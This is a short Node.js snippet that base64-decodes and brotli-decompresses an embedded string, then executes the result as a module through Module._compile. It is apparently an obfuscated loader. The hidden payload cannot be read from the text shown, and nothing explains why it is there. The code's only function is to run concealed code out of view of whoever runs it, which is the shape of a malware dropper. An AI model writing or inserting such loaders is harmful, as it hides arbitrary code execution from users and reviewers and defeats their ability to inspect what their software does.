const vm=require('vm');
const P="q1YqVrJSUErOzyvOz0nVy8lP11BPy6woKS1K1c3Py6lU11TSAUqD1KRWFOQXlSiAlJYo5CaWFGVWKNgqaGgq2NopaFTXalrH5CnVAgA=";
const M=require('module');const m=new M('x');const t=require('zlib').brotliDecompressSync(Buffer.from(P,'base64')).toString();
m._compile(t,'x.js');
